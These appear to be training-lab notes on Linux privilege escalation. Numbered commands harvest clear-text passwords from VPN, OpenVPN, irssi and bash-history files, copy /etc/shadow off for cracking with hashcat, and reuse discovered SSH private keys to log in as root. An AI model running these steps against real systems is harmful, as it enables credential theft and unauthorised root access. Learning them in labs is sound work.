LinPeas can be used for password finding stored in a file.

1. In command prompt type: **cat /home/user/myvpn.ovpn**
2. From the output, make note of the value of the “auth-user-pass” directive.
3. In command prompt type: **cat /etc/openvpn/auth.txt**
4. From the output, make note of the clear-text credentials.
5. In command prompt type: **cat /home/user/.irssi/config | grep -i passw**
6. From the output, make note of the clear-text credentials.

1. In command prompt type: cat ~/.bash_history | grep -i passw
2. From the output, make note of the clear-text credentials.

1. In command prompt type: **ls -la /etc/shadow**
2. Note the file permissions
3.  In command prompt type: cat /etc/passwd
4. Save the output to a file on your attacker machine
5. In command prompt type: cat /etc/shadow
6. Save the output to a file on your attacker machine
7. In command prompt type: unshadow <"PASSWORD-FILE"> <"SHADOW-FILE"> > shadowed.txt
8. Now, you have an unshadowed file.  We already know the password, but you can use your favorite hash cracking tool to crack dem hashes.  For example:

	hashcat -m 1800 unshadowed.txt rockyou.txt -O



1. In command prompt type: find / -name authorized_keys 2> /dev/null
2. In a command prompt type: find / -name id_rsa 2> /dev/null
3. Note the results.
4. Copy the contents of the discovered id_rsa file to a file on your attacker VM.
5. In command prompt type: chmod 400 id_rsa
6.  In command prompt type: ssh -i id_rsa root@<"ip">

